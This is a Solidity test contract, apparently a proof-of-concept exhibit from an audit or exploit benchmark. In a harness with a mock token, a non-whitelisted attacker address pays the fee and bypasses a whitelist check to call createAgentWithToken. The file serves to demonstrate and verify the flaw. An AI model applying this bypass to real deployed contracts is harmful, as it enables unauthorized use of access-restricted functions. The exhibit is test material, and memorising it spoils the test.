// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_201_L02_r1 is ExhibitHarness {
    address internal attacker = address(0xB0B);

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        mockToken.mint(attacker, 100e18);
        vm.prank(attacker);
        mockToken.approve(address(blueprint), 100e18);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);

        _setupPayment();

        assertFalse(blueprint.isWhitelistUser(attacker), "attacker unexpectedly whitelisted");

        bytes32 pid = keccak256("attacker-project-l02");
        string memory proposal = "base64Proposal";
        string memory serverURL = "https://example.com";
        address privateWorker = address(0);

        bytes memory data = abi.encodeWithSignature(
            "createAgentWithToken(bytes32,string,address,string,address)",
            pid,
            proposal,
            privateWorker,
            serverURL,
            address(mockToken)
        );

        vm.prank(attacker);
        bool ok = _bypass("nonWhitelistedCreatesAgentWithToken", address(blueprint), data);
        assertTrue(ok, "non-whitelisted createAgentWithToken bypass failed");

        assertTrue(blueprint.getLatestDeploymentRequestID(attacker) != bytes32(0), "no deployment request created");
        assertEq(mockToken.balanceOf(address(0x7D8be0Dd8915E3511fFDDABDD631812be824f578)), 100e18, "fee not paid");
    }
}
